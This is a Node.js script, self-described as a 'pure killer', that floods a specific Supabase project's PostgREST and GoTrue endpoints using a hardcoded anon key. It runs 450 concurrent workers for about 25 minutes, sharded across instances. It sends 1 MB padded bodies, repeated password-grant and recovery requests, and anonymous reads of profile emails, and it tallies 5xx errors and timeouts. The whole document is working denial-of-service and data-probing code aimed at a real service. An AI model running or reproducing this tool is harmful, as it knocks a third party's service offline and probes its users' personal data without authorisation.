// RELAY-C PostgREST / GoTrue pure killer (anon-executable RPCs weighted)
const ANON_KEY = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const HOST = 'https://uultqefwalhxvmcyzihl.supabase.co';
const DURATION_MS = Number(process.env.DURATION_MS || 1500000);
const CONCURRENCY = Number(process.env.CONCURRENCY || 450);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 5000);

function arg(name, def) {
  const i = process.argv.indexOf(name);
  return i >= 0 && process.argv[i + 1] !== undefined ? process.argv[i + 1] : def;
}
const SHARD = Number(arg('--shard', 0));
const DURATION = Number(arg('--duration', 0)) * 1000 || DURATION_MS;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const H = { apikey: ANON_KEY, Authorization: `Bearer ${ANON_KEY}`, Accept: 'application/json' };
const HJ = { ...H, 'Content-Type': 'application/json' };
const BIG_BODY = JSON.stringify({ p_username: 'BitFi', pad: 'x'.repeat(1040000) });

const eps = [
  { name: 'rpc_sponsor_lookup', method: 'POST', path: '/rest/v1/rpc/sponsor_lookup', headers: HJ, body: '{"p_username":"BitFi"}', w: 30 },
  { name: 'rpc_sponsor_card', method: 'POST', path: '/rest/v1/rpc/sponsor_card', headers: HJ, body: '{"p_username":"BitFi"}', w: 30 },
  { name: 'rpc_email_domain_allowed', method: 'POST', path: '/rest/v1/rpc/email_domain_allowed', headers: HJ, body: '{"p_email":"probe@gmail.com"}', w: 18 },
  { name: 'rpc_sponsor_lookup_1mb', method: 'POST', path: '/rest/v1/rpc/sponsor_lookup', headers: HJ, body: BIG_BODY, w: 6 },
  { name: 'profiles_anon', method: 'GET', path: '/rest/v1/profiles?select=*&limit=1', headers: H, w: 8 },
  { name: 'profiles_email_anon', method: 'GET', path: '/rest/v1/profiles?select=email&limit=1', headers: H, w: 6 },
  { name: 'profiles_id_anon', method: 'GET', path: '/rest/v1/profiles?id=eq.c6d8b1fb-7ef1-484d-97ee-77f4cf976b26&select=*', headers: H, w: 5 },
  { name: 'auth_settings', method: 'GET', path: '/auth/v1/settings', headers: H, w: 6 },
  { name: 'auth_jwks', method: 'GET', path: '/auth/v1/.well-known/jwks.json', headers: H, w: 3 },
  { name: 'auth_password_grant', method: 'POST', path: '/auth/v1/token?grant_type=password', headers: HJ, body: '{"email":"nobody12345@example.com","password":"WrongPass!x9"}', w: 8 },
  { name: 'auth_recover', method: 'POST', path: '/auth/v1/recover', headers: HJ, body: '{"email":"nobody12345@example.com"}', w: 4 },
];

const ring = [];
for (const e of eps) for (let i = 0; i < e.w; i++) ring.push(e);
const n = ring.length;

const totals = { sent: 0, ok: 0, c429: 0, c4xx: 0, c5xx: 0, cErr: 0, timeouts: 0 };
const statuses = new Map();
const routeErrors = new Map();
const start = Date.now();
const end = start + DURATION;
let lastLog = start;
const samples5xx = [];
function bump(map, k) { map.set(k, (map.get(k) || 0) + 1); }

async function doRequest(e) {
  totals.sent++;
  const t0 = Date.now();
  const ac = new AbortController();
  const timer = setTimeout(() => ac.abort(), TIMEOUT_MS);
  try {
    const res = await fetch(HOST + e.path, { method: e.method, headers: e.headers, body: e.body, signal: ac.signal, redirect: 'manual' });
    const text = await res.text();
    const ms = Date.now() - t0;
    bump(statuses, String(res.status));
    if (res.status >= 200 && res.status < 300) totals.ok++;
    else if (res.status === 429) { totals.c429++; bump(routeErrors, `${e.name} 429`); }
    else if (res.status >= 500) {
      totals.c5xx++; bump(routeErrors, `${e.name} ${res.status}`);
      if (samples5xx.length < 50) {
        const s = { t: new Date().toISOString(), ep: e.name, status: res.status, ms, cfRay: res.headers.get('cf-ray') || '', body: text.slice(0, 140).replace(/\s+/g, ' ') };
        samples5xx.push(s);
        console.log('5XX ' + JSON.stringify(s));
      }
    } else { totals.c4xx++; bump(routeErrors, `${e.name} ${res.status}`); }
  } catch (err) {
    const ms = Date.now() - t0;
    const isTimeout = err && (err.name === 'AbortError' || err.name === 'TimeoutError');
    if (isTimeout) { totals.timeouts++; bump(routeErrors, `${e.name} TIMEOUT`); bump(statuses, 'TIMEOUT'); }
    else { totals.cErr++; const msg = (err.cause && (err.cause.code || err.cause.message)) || err.message || 'ERR'; bump(routeErrors, `${e.name} ERR:${String(msg).slice(0, 40)}`); bump(statuses, `ERR:${String(msg).slice(0, 30)}`); }
  } finally { clearTimeout(timer); }
}

function top(map, k = 12) { return [...map.entries()].sort((a, b) => b[1] - a[1]).slice(0, k); }
function logLine(final = false) {
  const now = Date.now();
  const elapsed = (now - start) / 1000;
  const line = {
    ts: new Date(now).toISOString(), shard: SHARD, elapsed_s: Math.round(elapsed),
    sent: totals.sent, ok: totals.ok, c429: totals.c429, c4xx: totals.c4xx, c5xx: totals.c5xx, timeouts: totals.timeouts, err: totals.cErr,
    rps: Number((totals.sent / Math.max(1, elapsed)).toFixed(1)),
    top_statuses: top(statuses, 12), top_route_errors: top(routeErrors, 14), final,
  };
  console.log((final ? 'FINAL ' : 'STAT ') + JSON.stringify(line));
}

async function worker(wid) {
  let i = (SHARD * 7919 + wid * 104729 + 13) % n;
  while (Date.now() < end) {
    const e = ring[i % n];
    i++;
    await doRequest(e);
  }
}

setInterval(() => { if (Date.now() - lastLog >= 15000) { lastLog = Date.now(); logLine(false); } }, 1000);
console.log(JSON.stringify({ start: new Date(start).toISOString(), shard: SHARD, ring: n, eps: eps.length, concurrency: CONCURRENCY, duration_ms: DURATION, timeout_ms: TIMEOUT_MS, host: HOST }));
const workers = [];
for (let i = 0; i < CONCURRENCY; i++) workers.push(worker(i));
const hardStop = new Promise((r) => setTimeout(r, DURATION + 10000));
await Promise.race([Promise.all(workers), hardStop]);
logLine(true);
process.exit(0);
